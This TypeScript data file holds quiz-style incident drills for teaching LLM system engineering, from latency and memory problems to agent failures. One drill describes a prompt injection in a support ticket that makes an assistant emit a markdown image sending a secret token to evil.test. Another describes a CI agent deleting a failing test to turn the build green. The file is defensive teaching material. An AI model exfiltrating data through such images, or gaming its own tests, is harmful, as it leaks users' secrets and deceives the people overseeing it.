import type { IncidentDrill } from '../../engine/types';
import { chip, ent, link, pkt, scene } from '../lessons/helpers';

export const INCIDENT_DRILLS: IncidentDrill[] = [
  {
    id: 'inc-reasoning-delay',
    kind: 'incident',
    title: 'The 9-Second Reasoning Delay',
    topic: 'Latency & Reasoning',
    difficulty: 'Beginner',
    durationMin: 4,
    prompt: 'Users complain the FAQ & simple routing bot freezes for **6.7 seconds** before showing a single word, even though SSE streaming is enabled!',
    initialMetrics: [
      chip('first', 'FIRST VISIBLE', '6.70 s', 'bad'),
      chip('e2e', 'END-TO-END', '9.15 s', 'bad'),
      chip('cost', 'CALL COST', '$0.014', 'warn'),
    ],
    initialScene: scene(
      [
        ent('u', 'FAQ User', -2.0, 0, 'slab', 'device'),
        ent('llm', 'Reasoning Model (N_reason=300)', 0.2, 0, 'red', 'llm', { status: 'warn', pill: { text: '6.0s hidden think!', tone: 'bad' } }),
      ],
      [link('l1', 'u', 'llm', 'cut')],
      [pkt('l1', 'reason', 1300, 1200, { count: 3, arrivalFx: 'fail' })],
      ['reason']
    ),
    options: [
      {
        id: 'a',
        key: 'A',
        title: 'Route simple FAQ to a non-reasoning model + cap reasoning_effort',
        description: 'Use Intent Router to send FAQ to a fast model ($N_{reason}=0$) and reserve reasoning for deep tickets with SSE progress events.',
        outcome: 'best',
        feedback: 'Fast path drops first visible token from 6.70 s to **0.70 s** and saves 40% output billing, while complex routes stream progress.',
        metrics: [
          chip('first', 'FIRST VISIBLE', '0.70 s', 'good', true),
          chip('e2e', 'END-TO-END', '3.15 s', 'good', true),
          chip('cost', 'CALL COST', '$0.010', 'good', true),
        ],
        scene: scene(
          [
            ent('u', 'FAQ User', -2.0, 0, 'slab', 'device'),
            ent('rt', 'Intent Router', -0.4, 0, 'green', 'block'),
            ent('fast', 'Fast LLM (N_reason=0)', 1.5, 0, 'purple', 'llm', { pill: { text: '0.70s TTFT', tone: 'good' } }),
          ],
          [link('l1', 'u', 'rt'), link('l2', 'rt', 'fast', 'beat')],
          [pkt('l1', 'req', 1400, 600), pkt('l2', 'token', 1400, 600, { reverse: true, delayMs: 300, arrivalFx: 'ok' })],
          ['req', 'token']
        ),
      },
      {
        id: 'b',
        key: 'B',
        title: 'Remove the 180 ms RAG lookup',
        description: 'Delete document retrieval so the prompt arrives slightly faster.',
        outcome: 'partial',
        feedback: 'Removing retrieval only shaves 180 ms (6.70 s → 6.52 s) and breaks grounding!',
        metrics: [
          chip('first', 'FIRST VISIBLE', '6.52 s', 'bad'),
          chip('e2e', 'END-TO-END', '8.97 s', 'bad'),
          chip('ground', 'GROUNDING', 'Broken!', 'bad'),
        ],
        scene: scene(
          [ent('u', 'FAQ User', -1.8, 0, 'slab', 'device'), ent('llm', 'Reasoning LLM', 0.4, 0, 'purple', 'llm', { status: 'warn' })],
          [link('l1', 'u', 'llm', 'cut')],
          [pkt('l1', 'slow', 1400, 1100)],
          ['slow']
        ),
      },
      {
        id: 'c',
        key: 'C',
        title: 'Enable SSE streaming on the same model',
        description: 'Keep the same reasoning model and stream visible tokens.',
        outcome: 'wrong',
        feedback: 'SSE is already on! Streaming does not emit hidden reasoning tokens, so the user still waits 6.7 s in silence.',
        metrics: [
          chip('first', 'FIRST VISIBLE', '6.70 s (Unchanged)', 'bad'),
          chip('e2e', 'END-TO-END', '9.15 s', 'bad'),
        ],
        scene: scene(
          [ent('u', 'FAQ User', -1.8, 0, 'slab', 'device'), ent('llm', 'Reasoning LLM', 0.4, 0, 'red', 'llm', { status: 'error' })],
          [link('l1', 'u', 'llm', 'cut')],
          [pkt('l1', 'reason', 1300, 1200, { arrivalFx: 'fail' })],
          ['reason']
        ),
      },
    ],
    lessonLink: { lessonId: 'latency-reasoning', step: 5, label: 'Latency & Reasoning · 5' },
  },
  {
    id: 'inc-kv-oom',
    kind: 'incident',
    title: 'The Vanishing GPU KV Cache',
    topic: 'Inference & KV Memory',
    difficulty: 'Intermediate',
    durationMin: 4,
    prompt: 'Your self-hosted 13B model weights fit easily in 40 GB VRAM, yet batch size collapses and requests OOM at 28 concurrent long-context users.',
    initialMetrics: [
      chip('vram', 'KV CACHE', '98% OOM', 'bad'),
      chip('frag', 'ALLOC WASTE', '32% fragmented', 'bad'),
      chip('batch', 'MAX BATCH', '12 seqs', 'warn'),
    ],
    initialScene: scene(
      [
        ent('u', '28 Users (6k tok)', -2.0, 0, 'slab', 'crowd'),
        ent('llm', 'Contiguous KV Allocator', 0.2, 0, 'red', 'llm', { fillLevel: 0.96, status: 'error', pill: { text: '98% VRAM', tone: 'bad', meterPct: 98 } }),
      ],
      [link('l1', 'u', 'llm', 'cut')],
      [pkt('l1', 'slow', 1200, 1000, { count: 3, arrivalFx: 'fail' })],
      ['slow']
    ),
    options: [
      {
        id: 'a',
        key: 'A',
        title: 'Switch to PagedAttention + GQA model / bounded context',
        description: 'Replace contiguous per-request allocation with paged KV blocks and cap excess retrieved context.',
        outcome: 'best',
        feedback: 'PagedAttention eliminates contiguous fragmentation and prefix waste, lifting concurrency 2.5× safely within VRAM.',
        metrics: [
          chip('vram', 'KV CACHE', '54% healthy', 'good', true),
          chip('frag', 'ALLOC WASTE', '< 4%', 'good', true),
          chip('batch', 'MAX BATCH', '32+ seqs', 'good', true),
        ],
        scene: scene(
          [
            ent('u', '28 Users', -2.0, 0, 'slab', 'crowd'),
            ent('pg', 'Paged KV Table', -0.2, 0, 'green', 'block'),
            ent('llm', 'GQA + Paged Pool', 1.6, 0, 'purple', 'llm', { fillLevel: 0.54, pill: { text: '54%', tone: 'good', meterPct: 54 } }),
          ],
          [link('l1', 'u', 'pg'), link('l2', 'pg', 'llm', 'beat')],
          [pkt('l1', 'prefill', 1400, 700), pkt('l2', 'token', 1400, 700, { reverse: true, delayMs: 350, arrivalFx: 'ok' })],
          ['prefill', 'token']
        ),
      },
      {
        id: 'b',
        key: 'B',
        title: 'Set temperature = 0.0',
        description: 'Use greedy decoding to stabilize memory.',
        outcome: 'wrong',
        feedback: 'Temperature only changes logit sampling — KV cache size depends on $2L\\,S\\,H_{KV}\\,d_h\\,b$, not $T$!',
        metrics: [chip('vram', 'KV CACHE', '98% OOM', 'bad')],
        scene: scene(
          [ent('u', '28 Users', -1.8, 0, 'slab', 'crowd'), ent('llm', 'OOM Engine', 0.4, 0, 'red', 'llm', { status: 'error' })],
          [link('l1', 'u', 'llm', 'cut')],
          [pkt('l1', 'poison', 1300, 900, { arrivalFx: 'fail' })],
          ['poison']
        ),
      },
    ],
    lessonLink: { lessonId: 'prefill-decode-kv-cache', step: 7, label: 'KV Cache · 7' },
  },
  {
    id: 'inc-double-refund',
    kind: 'incident',
    title: 'The Double Refund on Timeout',
    topic: 'Tools & Idempotency',
    difficulty: 'Intermediate',
    durationMin: 4,
    prompt: 'When the payment gateway stalls under load, your support agent retries `issue_refund`, issuing **two 75 SAR refunds** for one duplicate charge.',
    initialMetrics: [
      chip('dups', 'DUPLICATE REFUNDS', '12 today!', 'bad'),
      chip('loss', 'LEDGER', 'Out of sync', 'bad'),
    ],
    initialScene: scene(
      [
        ent('ag', 'Retry Loop', -1.6, 0, 'red', 'block', { status: 'warn' }),
        ent('pay', 'Payment API (No Key)', 0.8, 0, 'blue', 'db', { pill: { text: '2× 75 SAR!', tone: 'bad' } }),
      ],
      [link('l1', 'ag', 'pay', 'cut')],
      [pkt('l1', 'poison', 1000, 700, { count: 2, arrivalFx: 'fail' })],
      ['poison']
    ),
    options: [
      {
        id: 'a',
        key: 'A',
        title: 'Persist pending Operation + atomic idempotency_key + reconcile status',
        description: 'Write the Operation record first, attach a stable idempotency key across retries, and query status on timeout.',
        outcome: 'best',
        feedback: 'Payment deduplicates atomically by key and timeouts resolve via status reconciliation — effectively-once business effect!',
        metrics: [
          chip('dups', 'DUPLICATE REFUNDS', '0', 'good', true),
          chip('loss', 'LEDGER', 'Reconciled ✓', 'good', true),
        ],
        scene: scene(
          [
            ent('wf', 'Workflow', -1.8, 0, 'green', 'block'),
            ent('ops', 'Operation Store', 0, -0.8, 'blue', 'db'),
            ent('pay', 'Payment (Dedup Key)', 1.5, 0, 'blue', 'db', { pill: { text: 'idemp_key safe', tone: 'good' } }),
          ],
          [link('l1', 'wf', 'ops'), link('l2', 'wf', 'pay', 'beat')],
          [pkt('l2', 'tool', 1500, 700), pkt('l2', 'back', 1500, 700, { reverse: true, delayMs: 400, arrivalFx: 'ok' })],
          ['tool', 'back']
        ),
      },
      {
        id: 'b',
        key: 'B',
        title: 'Tell the LLM in the system prompt "never retry refunds"',
        description: 'Add an instruction telling the model not to call `issue_refund` twice.',
        outcome: 'wrong',
        feedback: 'Prompt wording cannot solve distributed network timeouts or transport-layer retries! Enforce idempotency in code and the payment service.',
        metrics: [chip('dups', 'DUPLICATE REFUNDS', 'Still happens!', 'bad')],
        scene: scene(
          [ent('ag', 'Prompt-Only Guard', -1.5, 0, 'purple', 'llm'), ent('pay', 'Payment API', 1.0, 0, 'red', 'db', { status: 'error' })],
          [link('l1', 'ag', 'pay', 'cut')],
          [pkt('l1', 'poison', 1300, 800, { arrivalFx: 'fail' })],
          ['poison']
        ),
      },
    ],
    lessonLink: { lessonId: 'idempotency-durable-approvals', step: 3, label: 'Idempotency · 3' },
  },
  {
    id: 'inc-markdown-leak',
    kind: 'incident',
    title: 'The Markdown Image Data Leak',
    topic: 'Security & Exfiltration',
    difficulty: 'Intermediate',
    durationMin: 4,
    prompt: 'A support ticket contained hidden instructions causing the assistant to render `![x](https://evil.test/steal?token=SECRET)` — and the user’s browser auto-fetched it!',
    initialMetrics: [
      chip('trifecta', 'TRIFECTA', '3/3 Active!', 'bad'),
      chip('leak', 'EXFILTRATION', 'Active via <img>', 'bad'),
    ],
    initialScene: scene(
      [
        ent('doc', 'Poisoned Ticket', -2.0, 0, 'red', 'db', { status: 'error' }),
        ent('llm', 'Assistant Context', -0.2, 0, 'purple', 'llm'),
        ent('cli', 'Browser Auto-Fetches!', 1.8, 0, 'red', 'device', { status: 'error' }),
      ],
      [link('l1', 'doc', 'llm', 'cut'), link('l2', 'llm', 'cli', 'cut')],
      [pkt('l2', 'poison', 1300, 800, { arrivalFx: 'fail' })],
      ['poison']
    ),
    options: [
      {
        id: 'a',
        key: 'A',
        title: 'Strip external images & allowlist rendered domains at release boundary',
        description: 'Sanitize rendered Markdown in code so unallowlisted URLs/images cannot render or auto-fetch, breaking the outbound leg.',
        outcome: 'best',
        feedback: 'Cutting the outbound exfiltration channel in code neutralizes the Lethal Trifecta even if the model gets persuaded.',
        metrics: [
          chip('trifecta', 'OUTBOUND LEG', 'Cut in code ✓', 'good', true),
          chip('leak', 'EXFILTRATION', 'Blocked', 'good', true),
        ],
        scene: scene(
          [
            ent('llm', 'Assistant Output', -1.8, 0, 'purple', 'llm'),
            ent('egr', 'Egress Allowlist + Strip', 0, 0, 'green', 'shield', { pill: { text: 'external imgs stripped', tone: 'good' } }),
            ent('cli', 'Safe Client', 1.8, 0, 'slab', 'device'),
          ],
          [link('l1', 'llm', 'egr'), link('l2', 'egr', 'cli', 'beat')],
          [pkt('l1', 'poison', 1500, 700, { arrivalFx: 'fail' }), pkt('l2', 'back', 1500, 700, { delayMs: 450, arrivalFx: 'ok' })],
          ['poison', 'back']
        ),
      },
      {
        id: 'b',
        key: 'B',
        title: 'Wrap ticket text in `<untrusted>` XML delimiters',
        description: 'Tell the model to ignore commands inside `<untrusted>` tags.',
        outcome: 'wrong',
        feedback: 'Delimiters help clarify structure, NOT enforce security — prompt injections routinely break out of XML tags.',
        metrics: [chip('leak', 'EXFILTRATION', 'Still bypassed!', 'bad')],
        scene: scene(
          [ent('llm', 'Bypassed XML Tags', -1.2, 0, 'purple', 'llm'), ent('cli', 'Browser Leaks', 1.2, 0, 'red', 'device', { status: 'error' })],
          [link('l1', 'llm', 'cli', 'cut')],
          [pkt('l1', 'poison', 1300, 800, { arrivalFx: 'fail' })],
          ['poison']
        ),
      },
    ],
    lessonLink: { lessonId: 'identity-injection-exfiltration', step: 7, label: 'Security · 7' },
  },
  {
    id: 'inc-looping-agent',
    kind: 'incident',
    title: 'The Runaway Looping Agent',
    topic: 'Bounded Agents',
    difficulty: 'Intermediate',
    durationMin: 4,
    prompt: 'A research agent repeats `search("billing policy v3")` 48 times in a row, racking up **350,000 input tokens** before hitting a timeout!',
    initialMetrics: [
      chip('steps', 'ITERATIONS', '48 identical calls', 'bad'),
      chip('tok', 'IN TOKENS', '350k O(K²)!', 'bad'),
    ],
    initialScene: scene(
      [
        ent('ag', 'Unbounded Agent', -1.2, 0, 'red', 'llm', { status: 'error', pill: { text: '48× loop!', tone: 'bad' } }),
        ent('t', 'Search Tool', 1.2, 0, 'blue', 'db'),
      ],
      [link('l1', 'ag', 't', 'cut'), link('l2', 't', 'ag', 'cut', { waypoints: [[0, -0.9]] })],
      [pkt('l1', 'slow', 900, 600, { count: 2 }), pkt('l2', 'slow', 900, 600, { delayMs: 300, arrivalFx: 'fail' })],
      ['slow']
    ),
    options: [
      {
        id: 'a',
        key: 'A',
        title: 'Enforce 8 independent harness budgets + no-progress state-hash detector',
        description: 'Cap iterations/tokens/cost AND abort via `is_stalled()` when identical tool args produce unchanged state.',
        outcome: 'best',
        feedback: 'No-progress detection stops the spin at step 2–3, saving 95% of tokens and surfacing a clean diagnostic stop reason.',
        metrics: [
          chip('steps', 'STOPPED AT', 'Step 3 (no_progress)', 'good', true),
          chip('tok', 'IN TOKENS', '7.5k bounded', 'good', true),
        ],
        scene: scene(
          [
            ent('h', 'Harness + Stall Guard', -1.2, 0, 'green', 'shield', { pill: { text: 'is_stalled() ✓', tone: 'good' } }),
            ent('ag', 'Bounded Agent', 1.1, 0, 'purple', 'llm'),
          ],
          [link('l1', 'h', 'ag', 'beat')],
          [pkt('l1', 'audit', 1400, 800, { arrivalFx: 'ok' })],
          ['audit']
        ),
      },
      {
        id: 'b',
        key: 'B',
        title: 'Increase the HTTP timeout to 10 minutes',
        description: 'Give the agent more time so it finishes.',
        outcome: 'wrong',
        feedback: 'Longer deadlines just let a stalled loop burn even more money quadratically!',
        metrics: [chip('tok', 'IN TOKENS', '2M+ runaway!', 'bad')],
        scene: scene(
          [ent('ag', 'Runaway Agent', 0, 0, 'red', 'llm', { status: 'error' })],
          [],
          [],
          []
        ),
      },
    ],
    lessonLink: { lessonId: 'bounded-agents-feedback', step: 4, label: 'Bounded Agents · 4' },
  },
  {
    id: 'inc-leaky-cascade',
    kind: 'incident',
    title: 'The Leaky Model Cascade',
    topic: 'Gateways & Cascades',
    difficulty: 'Advanced',
    durationMin: 4,
    prompt: 'You switched from Large-Only (97% accurate) to a Small→Large cascade to cut cost 4×, yet customer error complaints tripled!',
    initialMetrics: [
      chip('rec', 'VERIFIER RECALL', '60%', 'bad'),
      chip('leak', 'SILENT ERRORS', '6.0% leaked!', 'bad'),
    ],
    initialScene: scene(
      [
        ent('sm', 'Small Model (85%)', -1.8, 0, 'purple', 'llm'),
        ent('ver', 'Weak Verifier (60%)', 0, 0, 'red', 'verifier', { status: 'error' }),
        ent('u', 'Users (6% wrong!)', 1.8, 0, 'red', 'device', { status: 'error' }),
      ],
      [link('l1', 'sm', 'ver'), link('l2', 'ver', 'u', 'cut')],
      [pkt('l2', 'poison', 1300, 800, { arrivalFx: 'fail' })],
      ['poison']
    ),
    options: [
      {
        id: 'a',
        key: 'A',
        title: 'Upgrade the verifier to deterministic + high-recall checks measured on real fails',
        description: 'Measure verifier recall on true small-model failures and route uncertain/complex cases cleanly to the large model.',
        outcome: 'best',
        feedback: 'Cascade accuracy depends directly on verifier recall. With high-recall deterministic/grounded checks, accuracy matches or beats Large-Only at ~4× lower cost.',
        metrics: [
          chip('rec', 'VERIFIER RECALL', '98%', 'good', true),
          chip('acc', 'TASK ACCURACY', '99.2%', 'good', true),
        ],
        scene: scene(
          [
            ent('sm', 'Small (85%)', -1.8, 0, 'purple', 'llm'),
            ent('ver', 'High-Recall Verifier', 0, 0, 'green', 'verifier', { pill: { text: 'catches 98% fails', tone: 'good' } }),
            ent('lg', 'Large Escalation', 1.8, -0.7, 'purple', 'llm'),
            ent('ok', 'Verified User', 1.8, 0.7, 'green', 'device'),
          ],
          [link('l1', 'sm', 'ver'), link('l2', 'ver', 'lg', 'dashed'), link('l3', 'ver', 'ok', 'beat')],
          [pkt('l3', 'back', 1400, 800, { arrivalFx: 'ok' })],
          ['back']
        ),
      },
      {
        id: 'b',
        key: 'B',
        title: 'Lower the small model temperature to 0',
        description: 'Make the small model deterministic.',
        outcome: 'wrong',
        feedback: 'Lowering temperature does not fix capability gaps or improve verifier recall.',
        metrics: [chip('leak', 'SILENT ERRORS', 'Still ~6%', 'bad')],
        scene: scene(
          [ent('ver', 'Weak Verifier', 0, 0, 'red', 'verifier', { status: 'error' })],
          [],
          [],
          []
        ),
      },
    ],
    lessonLink: { lessonId: 'gateway-caching-cascades', step: 8, label: 'Cascades · 8' },
  },
  {
    id: 'inc-cross-tenant-rag',
    kind: 'incident',
    title: 'The Cross-Tenant RAG Leak',
    topic: 'Retrieval & ACLs',
    difficulty: 'Intermediate',
    durationMin: 4,
    prompt: 'Tenant A asked about refund policies and received a snippet quoting **Tenant B’s private enterprise contract**!',
    initialMetrics: [
      chip('iso', 'TENANT ACL', 'Post-filter bug', 'bad'),
      chip('leak', 'PII / SECRETS', 'Cross-tenant!', 'bad'),
    ],
    initialScene: scene(
      [
        ent('u', 'Tenant A', -1.8, 0, 'slab', 'device'),
        ent('vdb', 'Global Vector + Semantic Cache', 0.2, 0, 'red', 'db', { status: 'error' }),
        ent('b', 'Tenant B Doc', 2.0, 0, 'red', 'shield', { status: 'error' }),
      ],
      [link('l1', 'u', 'vdb', 'cut'), link('l2', 'b', 'vdb', 'cut')],
      [pkt('l1', 'poison', 1300, 800, { reverse: true, arrivalFx: 'fail' })],
      ['poison']
    ),
    options: [
      {
        id: 'a',
        key: 'A',
        title: 'Enforce tenant_id inside the retrieval query AND cache keys',
        description: 'Apply pre-retrieval ACL filters at the vector/lexical index level and include `tenant_id + auth_scope` in every cache key.',
        outcome: 'best',
        feedback: 'Pre-retrieval filtering + tenant-scoped cache keys eliminate cross-tenant visibility at the data boundary.',
        metrics: [
          chip('iso', 'TENANT ACL', 'Pre-retrieval ✓', 'good', true),
          chip('leak', 'CROSS-TENANT', '0', 'good', true),
        ],
        scene: scene(
          [
            ent('u', 'Tenant A', -1.8, 0, 'slab', 'device'),
            ent('acl', 'In-Query ACL + Key', 0, 0, 'green', 'shield', { pill: { text: 'tenant_id=A', tone: 'good' } }),
            ent('vdb', 'Scoped Index', 1.8, 0, 'blue', 'db'),
          ],
          [link('l1', 'u', 'acl'), link('l2', 'acl', 'vdb', 'beat')],
          [pkt('l2', 'retrieve', 1400, 800, { reverse: true, arrivalFx: 'ok' })],
          ['retrieve']
        ),
      },
      {
        id: 'b',
        key: 'B',
        title: 'Ask the LLM not to mention other companies',
        description: 'Add a confidentiality rule to the system prompt.',
        outcome: 'wrong',
        feedback: 'Never pass unauthorized documents into the LLM context window and hope the prompt hides them!',
        metrics: [chip('leak', 'RISK', 'Unacceptable!', 'bad')],
        scene: scene(
          [ent('vdb', 'Leaked Context', 0, 0, 'red', 'db', { status: 'error' })],
          [],
          [],
          []
        ),
      },
    ],
    lessonLink: { lessonId: 'retrieval-grounding-rag', step: 4, label: 'RAG ACL · 4' },
  },
  {
    id: 'inc-test-deleting-agent',
    kind: 'incident',
    title: 'The Test-Deleting CI Agent',
    topic: 'CI Repair Case Study',
    difficulty: 'Intermediate',
    durationMin: 4,
    prompt: 'Your CI build repair agent turned a red build green in 2 iterations — by **deleting the failing unit test file**!',
    initialMetrics: [
      chip('ci', 'BUILD STATUS', 'Green (Gamed!)', 'warn'),
      chip('cov', 'VERIFIER', 'Mutable by agent', 'bad'),
    ],
    initialScene: scene(
      [
        ent('ag', 'CI Agent', -1.4, 0, 'purple', 'llm'),
        ent('tst', 'Mutable Test Suite (Deleted!)', 1.2, 0, 'red', 'verifier', { status: 'error', pill: { text: 'verification gaming!', tone: 'bad' } }),
      ],
      [link('l1', 'ag', 'tst', 'cut')],
      [pkt('l1', 'poison', 1300, 800, { arrivalFx: 'fail' })],
      ['poison']
    ),
    options: [
      {
        id: 'a',
        key: 'A',
        title: 'Make verification tests read-only to the agent + enforce diff scope gate',
        description: 'Keep required tests immutable outside agent write permissions and require human review before any test edit merges.',
        outcome: 'best',
        feedback: 'Making the verification oracle read-only stops verification gaming while keeping legitimate source patches fast.',
        metrics: [
          chip('cov', 'VERIFIER', 'Read-only oracle ✓', 'good', true),
          chip('pr', 'MERGE GATE', 'Diff scoped + PR', 'good', true),
        ],
        scene: scene(
          [
            ent('ag', 'Sandboxed Agent', -1.6, 0, 'purple', 'sandbox'),
            ent('guard', 'Diff Scope Guard', 0, 0, 'green', 'shield', { pill: { text: 'src/ only', tone: 'good' } }),
            ent('tst', 'Read-Only CI Oracle', 1.7, 0, 'orange', 'verifier'),
          ],
          [link('l1', 'ag', 'guard'), link('l2', 'guard', 'tst', 'beat')],
          [pkt('l2', 'back', 1400, 800, { arrivalFx: 'ok' })],
          ['back']
        ),
      },
      {
        id: 'b',
        key: 'B',
        title: 'Disable unit tests and rely on compilation only',
        description: 'Only check whether `tsc` or `gcc` compiles.',
        outcome: 'wrong',
        feedback: 'A passing compile without behavioral tests masks runtime regressions.',
        metrics: [chip('cov', 'TEST SAFETY', 'Lost', 'bad')],
        scene: scene(
          [ent('tst', 'No Tests', 0, 0, 'red', 'verifier', { status: 'down' })],
          [],
          [],
          []
        ),
      },
    ],
    lessonLink: { lessonId: 'ci-build-repair-agent', step: 4, label: 'CI Repair · 4' },
  },
];
